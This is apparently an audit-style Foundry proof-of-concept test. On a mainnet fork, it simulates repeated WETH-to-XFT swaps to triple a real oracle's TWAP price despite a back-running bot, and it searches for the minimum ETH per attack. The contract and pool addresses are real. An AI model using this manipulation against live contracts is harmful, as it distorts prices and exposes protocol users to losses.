// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {Test, console} from "forge-std/Test.sol";

/// @dev Minimal pool interface (raw swap + callback based), inlined so the test
///      resolves against this repo's layout without the original project's
///      `contracts/...` remapping.
interface IUniswapV3Pool {
    function token0() external view returns (address);
    function token1() external view returns (address);
    function liquidity() external view returns (uint128);
    function swap(
        address recipient,
        bool zeroForOne,
        int256 amountSpecified,
        uint160 sqrtPriceLimitX96,
        bytes calldata data
    ) external returns (int256 amount0, int256 amount1);
}

interface IERC20 {
    function balanceOf(address account) external view returns (uint256);
    function transfer(address to, uint256 amount) external returns (bool);
}

/// @dev Only the price bounds are used by this test.
library TickMath {
    uint160 internal constant MIN_SQRT_RATIO = 4295128739;
    uint160 internal constant MAX_SQRT_RATIO = 1461446703485210103287273052203988822378723970342;
}

interface IOracle {
    function getV3SqrtPrice(address uniswapV3Pool, uint32 _intervalShort, uint32 _intervalLong)
        external
        view
        returns (uint160 sqrtPriceX96);

    function getV3SqrtPriceAvg(address uniswapV3Pool, uint32 _interval) external view returns (uint160 sqrtPriceX96);
}

interface IChainlinkFeed {
    function latestRoundData()
        external
        view
        returns (uint80 roundId, int256 answer, uint256 startedAt, uint256 updatedAt, uint80 answeredInRound);
}

/// Realistic-ish ETH-only oracle push vs a next-block arb bot.
///
/// Pool: XFT/WETH (XFT = token0). `getV3SqrtPrice` = min(short, long, spot).
///
/// Assumptions (closer to mainnet arb than "bot every N blocks idle"):
/// - Attacker capital is ETH only (WETH → XFT to raise spot).
/// - A bot back-runs on the *next* block and fully reverses the attacker's fill.
/// - Attacker re-attacks on the block after that (no idle restored dwell beyond the bot block).
/// - Cadence = 24s: 12s elevated + 12s restored (50% duty). Measure before the bot.
/// - Find the smallest per-attack ETH that reaches 3x within the long TWAP window.
contract OracleTest is Test {
    uint32 constant SHORT = 180;
    uint32 constant LONG = 1800;
    uint256 constant BLOCK_TIME = 12;
    /// attack block + bot block
    uint256 constant CYCLE_BLOCKS = 2;
    uint256 constant MAX_CYCLES = LONG / (CYCLE_BLOCKS * BLOCK_TIME) + 5; // ~80

    IChainlinkFeed constant ETH_USD = IChainlinkFeed(0x5f4eC3Df9cbd43714FE2740f5E3616155c5b8419);

    IOracle oracle = IOracle(0x17881b9B731c78a546E5ab9dED28798b7C68CFA7);
    IUniswapV3Pool v3Pool = IUniswapV3Pool(0x701B319AFF36311F720f0a1ebD6636Dd84Bb3E8B);

    address token0; // XFT
    address token1; // WETH

    struct RunResult {
        bool reached;
        uint160 endPrice;
        uint256 elapsed;
        uint256 cycles;
        uint256 ethSpent;
        uint256 ethPerAttack;
    }

    function setUp() public {
        vm.createSelectFork("mainnet", 26490369);

        token0 = v3Pool.token0();
        token1 = v3Pool.token1();

        (uint80 roundId, int256 answer,, uint256 updatedAt, uint80 answeredInRound) = ETH_USD.latestRoundData();
        vm.mockCall(
            address(ETH_USD),
            abi.encodeWithSelector(IChainlinkFeed.latestRoundData.selector),
            abi.encode(roundId, answer, uint256(0), updatedAt, answeredInRound)
        );
    }

    function test_oracle_realistic_min_eth() public {
        uint160 startPrice = _price();
        uint256 target = uint256(startPrice) * 3;

        console.log("start getV3SqrtPrice", startPrice);
        console.log("target start*3", target);

        // Binary search per-attack ETH. Working capital ≈ ethPerAttack (recycled each bot reverse).
        uint256 lo = 50 ether;
        uint256 hi = 400 ether;
        uint256 best;
        RunResult memory bestRun;

        for (uint256 i; i < 16 && lo + 1 ether < hi; ++i) {
            uint256 mid = (lo + hi) / 2;
            uint256 snap = vm.snapshotState();
            RunResult memory run = _run(mid, startPrice, target);
            vm.revertToState(snap);
            if (run.reached) {
                best = mid;
                bestRun = run;
                hi = mid;
            } else {
                lo = mid;
            }
        }

        require(best > 0, "3x unreachable under next-block full reverse bot");

        // Final run at minimum ethPerAttack.
        RunResult memory finalRun = _run(best, startPrice, target);

        console.log("end getV3SqrtPrice", finalRun.endPrice);
        console.log("elapsed seconds", finalRun.elapsed);
        console.log("cycles", finalRun.cycles);
        console.log("eth per attack wei", finalRun.ethPerAttack);
        console.log("eth spent wei (seed + fee topups)", finalRun.ethSpent);
        console.log("end/start x 1e6", uint256(finalRun.endPrice) * 1e6 / uint256(startPrice));
        console.log("short avg", oracle.getV3SqrtPriceAvg(address(v3Pool), SHORT));
        console.log("long avg", oracle.getV3SqrtPriceAvg(address(v3Pool), LONG));

        vm.assertTrue(finalRun.reached);
        vm.assertGe(uint256(finalRun.endPrice), target);
    }

    function _run(uint256 ethPerAttack, uint160 startPrice, uint256 target) internal returns (RunResult memory r) {
        uint256 startTs = block.timestamp;
        uint256 startBlock = block.number;
        deal(token1, address(this), ethPerAttack);

        r.ethPerAttack = ethPerAttack;
        r.ethSpent = ethPerAttack;
        r.endPrice = startPrice;

        for (uint256 i; i < MAX_CYCLES; ++i) {
            uint256 ethBal = IERC20(token1).balanceOf(address(this));
            if (ethBal < ethPerAttack) {
                uint256 need = ethPerAttack - ethBal;
                deal(token1, address(this), ethBal + need);
                r.ethSpent += need;
            }

            // Attack block: WETH → XFT (spot up). Hold this tick for 12s.
            (int256 amount0,) = _swapV3(false, int256(ethPerAttack));
            uint256 xftOut = uint256(-amount0);
            if (xftOut == 0) break;

            vm.warp(startTs + (i * CYCLE_BLOCKS + 1) * BLOCK_TIME);
            vm.roll(startBlock + i * CYCLE_BLOCKS + 1);

            // Measure at end of elevated window (bot about to land).
            r.endPrice = _price();
            r.cycles = i + 1;
            r.elapsed = (i * CYCLE_BLOCKS + 1) * BLOCK_TIME;
            if (uint256(r.endPrice) >= target) {
                r.reached = true;
                return r;
            }

            // Bot block: full reverse of the attacker's XFT fill, then attacker re-attacks
            // on the next loop iteration (no extra idle restored blocks).
            _swapV3(true, int256(xftOut));

            vm.warp(startTs + (i * CYCLE_BLOCKS + 2) * BLOCK_TIME);
            vm.roll(startBlock + i * CYCLE_BLOCKS + 2);
        }
    }

    function _price() internal view returns (uint160) {
        return oracle.getV3SqrtPrice(address(v3Pool), SHORT, LONG);
    }

    function _swapV3(bool zeroForOne, int256 amountSpecified) internal returns (int256 amount0, int256 amount1) {
        uint160 limit = zeroForOne ? TickMath.MIN_SQRT_RATIO + 1 : TickMath.MAX_SQRT_RATIO - 1;
        (amount0, amount1) = v3Pool.swap(address(this), zeroForOne, amountSpecified, limit, abi.encode(address(v3Pool)));
    }

    function uniswapV3SwapCallback(int256 amount0Delta, int256 amount1Delta, bytes calldata data) external {
        address pool = abi.decode(data, (address));
        require(msg.sender == pool, "Unauthorized caller");
        if (amount0Delta > 0) IERC20(token0).transfer(msg.sender, uint256(amount0Delta));
        if (amount1Delta > 0) IERC20(token1).transfer(msg.sender, uint256(amount1Delta));
    }
}